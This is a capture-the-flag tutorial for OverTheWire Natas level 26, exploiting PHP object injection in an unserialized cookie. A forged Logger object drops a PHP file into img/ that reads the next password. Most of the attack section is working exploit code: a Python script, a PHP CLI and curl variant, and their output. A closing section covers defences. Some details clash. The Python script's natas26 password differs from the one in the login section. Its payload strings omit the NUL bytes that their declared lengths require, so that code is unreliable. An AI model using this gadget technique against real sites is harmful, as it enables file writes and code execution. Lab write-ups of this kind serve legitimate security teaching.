---
title: "OverTheWire Natas — Level 25 → 26"
description: "A step by step tutorial for OverTheWire Natas Level 25 → 26 — Python-only exploit!"
pubDate: "2024-05-01"
slug: "overTheWire-Natas-Level-25-to-26"
category: "Web"
series: "natas"
seriesOrder: 26
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "serialization", "cookies-sessions"]
officialUrl: "https://overthewire.org/wargames/natas/natas26.html"
comments: true
readingTime: 6
---

## Login

URL: [http://natas26.natas.labs.overthewire.org](http://natas26.natas.labs.overthewire.org)  
Credentials: **natas26:cVXXwxMS3Y26n5UZU89QgpGmWCelaQlE**

```bash
curl -u natas26:cVXXwxMS3Y26n5UZU89QgpGmWCelaQlE \
  http://natas26.natas.labs.overthewire.org/
```

![homepage](/assets/images/natas/level-25-to-26/homepage.jpg)

---

## Task

The code reveals a **drawing app** that accepts `(x1, y1, x2, y2)` line coordinates via HTTP parameters, renders them onto a PNG image inside `img/`, and persists the canvas state across requests by unserializing user data from the `drawing` cookie:

```php
$drawing = unserialize(base64_decode($_COOKIE["drawing"]));
```

Instead of storing drawing arrays server-side inside `$_SESSION`, the application trusts a base64-encoded serialized blob straight from the client's browser. Alongside the canvas helpers, we also see a `Logger` class defined in the same script, with a `__destruct()` method that opens `$logFile` and writes `$exitMsg` into it when the object goes out of scope.
This is a classic **PHP Object Injection (POI)** vulnerability:

1. We can send a forged `Logger` object via cookie.
2. When unserialized, it will be stored and later destroyed.
3. On destruction, the `exitMsg` (our PHP payload) is written to `logFile` (we choose a `.php` file in `img/`).
4. Then we simply request that `.php` file to run arbitrary code.

---

## Dissecting the Gadget: PHP Serialization & Magic Methods

PHP's `unserialize()` doesn't just decode passive data—it reconstructs live PHP objects for any class already loaded in the current script's symbol table (or reachable via `spl_autoload_register()`), bypassing `__construct()` completely and populating properties directly from the incoming byte stream.

Look at the anatomy of a serialized `Logger` instance:

```text
O:6:"Logger":3:{s:15:"\0Logger\0logFile";s:10:"img/ax.php";...}
│ │    │     │
│ │    │     └── 3 properties follow
│ │    └──────── class name
│ └───────────── byte length of class name (6)
└─────────────── Object marker
```

Three under-the-hood details matter here:

* **Private property NUL-byte mangling:** In PHP's serialization format, `public` properties serialize by their plain name, `protected` properties prepend `\x00*\x00`, and `private` properties prepend `\x00<ClassName>\x00`. Notice that in `s:15:"LoggerlogFile"`, `"Logger"` (6 bytes) + `"logFile"` (7 bytes) only adds up to 13 printable characters, yet the length prefix is **`15`**. Those extra 2 bytes are literal NUL bytes (`\x00Logger\x00logFile`: `1 + 6 + 1 + 7 = 15`), and the same holds for `LoggerinitMsg` and `LoggerexitMsg` (also 15 bytes each). Text editors and Markdown renderers routinely strip raw `\x00` bytes on copy-paste, so understanding that byte-length math saves hours of silent `unserialize()` failures.
* **Exact string-length checks on payloads:** Every string field in PHP's wire format declares an explicit byte count (`s:10:"img/ax.php"`, `s:61:"<?php echo file_get_contents('/etc/natas_webpass/natas27');?>"`). If you shorten or lengthen the filename or PHP snippet by even one byte without updating `s:<len>:`, PHP's parser hits an unexpected delimiter and aborts the entire object.
* **Why type confusion still triggers `__destruct()`:** The application expects `$drawing` to be an array of coordinates, not a `Logger`. However, `unserialize()` instantiates whatever object is encoded in the cookie *before* the surrounding code ever checks its type or loops over it. Even when downstream drawing logic emits a warning or bails out on `$drawing`, the `Logger` object already lives in Zend's memory. Once the PHP request finishes—or `$drawing`'s reference count drops to zero—Zend automatically invokes `Logger::__destruct()`, writing our `$exitMsg` straight onto disk inside the web-writable `img/` directory.

```text
[Req 1] GET / with Cookie: drawing=base64(O:6:"Logger":3:{...})
           │
           ▼
    unserialize() builds Logger in memory (skips __construct)
           │
           ▼  (end of PHP request)
    Zend GC calls Logger::__destruct() ──► writes <?php ... ?> to img/ax.php

[Req 2] GET /img/ax.php ──► Apache executes dropped file ──► natas27 password
```

---

## Full Python Exploit

Because `img/` must be writable by the web server to store generated drawings—and Apache still executes `.php` files inside `img/`—dropping `img/ax.php` gives us a direct HTTP execution path. (When authoring your own serialized strings in Python, write `f"\x00Logger\x00logFile"` explicitly so the NUL bytes survive intact.)

```python
#!/usr/bin/env python3
import base64, requests

BASE = "http://natas26.natas.labs.overthewire.org/"
AUTH = ("natas26", "oGgWAJ7zcGT28vYazGo4rkhOPDhBu34T")

# Crafted Logger object:
#   logFile = "img/ax.php"
#   exitMsg = "<?php echo file_get_contents('/etc/natas_webpass/natas27');?>"
payload = (
    'O:6:"Logger":3:{'
    's:15:"LoggerlogFile";s:10:"img/ax.php";'
    's:15:"LoggerinitMsg";s:6:"foobar";'
    's:15:"LoggerexitMsg";s:61:"<?php echo file_get_contents(\'/etc/natas_webpass/natas27\');?>";}'
)

cookie_val = base64.b64encode(payload.encode()).decode()

with requests.Session() as s:
    s.auth = AUTH
    # 1) Send malicious cookie
    s.get(BASE, cookies={"drawing": cookie_val})
    print("[i] Sent malicious cookie, creating webshell...")

    # 2) Access the dropped PHP file
    shell_url = BASE + "img/ax.php"
    r2 = s.get(shell_url)
    print("[+] Response from shell:")
    print(r2.text.strip())
```

Run it:

```bash
python3 natas26_exploit.py
```

---

## Output

```
[i] Sent malicious cookie, creating webshell...
[+] Response from shell:
u3RRffXjysjgwFU6b9xa23i6prmUsYne
```


![result](/assets/images/natas/level-25-to-26/result.jpg)

---

## Password

```
u3RRffXjysjgwFU6b9xa23i6prmUsYne
```

---

## Alternative Approach: Generating the Gadget with PHP CLI

Hand-building `O:6:...` strings is error-prone once payloads get longer—every character you change in `$exitMsg` or `$logFile` shifts its `s:<len>:` prefix, and keeping raw NUL bytes intact in a shell string takes extra escaping. If PHP is installed locally, let PHP's own `serialize()` emit exact byte counts and NUL bytes for you, then send the result with `curl`. Notice that our local stub class doesn't need any of the real `Logger` methods (`__construct` or `__destruct`)—only the matching class name and `private` property names, because `serialize()` only records state:

```bash
COOKIE=$(php -r '
class Logger {
    private $logFile = "img/ax26.php";
    private $initMsg = "foobar";
    private $exitMsg = "<?php echo file_get_contents(\"/etc/natas_webpass/natas27\"); ?>";
}
echo base64_encode(serialize(new Logger()));
')

curl -s -u natas26:cVXXwxMS3Y26n5UZU89QgpGmWCelaQlE \
  -b "drawing=${COOKIE}" "http://natas26.natas.labs.overthewire.org/" > /dev/null

curl -s -u natas26:cVXXwxMS3Y26n5UZU89QgpGmWCelaQlE \
  "http://natas26.natas.labs.overthewire.org/img/ax26.php"
```

---

## Troubleshooting

* **Got blank page?** → Check that your payload uses `img/ax.php` and that you request that file after poisoning. Also remember that a filename already created by another player in the shared `img/` directory may hold different output—use a unique filename like `img/ax_yours.php` (and update `s:10:` to match its exact byte length).
* **Cookie encoding wrong?** → Ensure you base64-encode the serialized PHP string (and URL-encode if using curl, especially when `+` or `=` characters appear in the base64 output).
* **Payload not executed?** → Confirm the file ends with `.php` inside `img/`. Also verify that the relative path `img/ax.php` is writable by the Apache worker user—in Natas 26, `img/` works specifically because the GD image renderer writes generated `.png` canvases there on normal requests.
* **Silent `unserialize()` failure?** → Check two classic traps: missing `\x00` bytes around private property names (`s:15:` expects 15 bytes, not 13), or an off-by-one `s:<len>:` mismatch after editing `$exitMsg`. Even a 1-byte mismatch causes PHP's parser to emit an `E_NOTICE`, abort deserialization, and return `false` without instantiating `Logger`.

---

## Why This Matters in Production

Insecure deserialization (`unserialize()` in PHP, `pickle` in Python, `ObjectInputStream` in Java) consistently lands in the OWASP Top 10 because attackers don't need to upload code first—they only need *existing* classes on the application's classpath or autoloader (such as Composer dependencies), chained together as **POP (Property-Oriented Programming) gadgets**, to turn data parsing into arbitrary file writes or code execution.

* **Switch to data-only formats:** Replace `unserialize()` with `json_decode($raw, true)`. JSON encodes scalars and associative arrays only; it has no syntax to instantiate classes or fire `__destruct()` / `__wakeup()` magic methods. If legacy code strictly requires `unserialize()`, passing `['allowed_classes' => false]` turns objects into inert `__PHP_Incomplete_Class` stubs, though migrating to JSON eliminates the parser attack surface altogether.
* **Authenticate client-side state:** If serialized state must live in a cookie, sign it with `hash_hmac('sha256', $payload, $secret)` and verify via `hash_equals()` *before* decoding—never trust unsigned client blobs.
* **Strip execution from writable web directories:** Directories like `img/` or `uploads/` should never interpret PHP. Disable the PHP handler on static asset paths (`php_flag engine off` in Apache or explicit `location` denies in Nginx) so even an arbitrary file write cannot become instant RCE.

---

**Boom 🎉** Another step forward: we exploited **PHP object injection via unserialize()** to gain code execution. On to **natas27**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
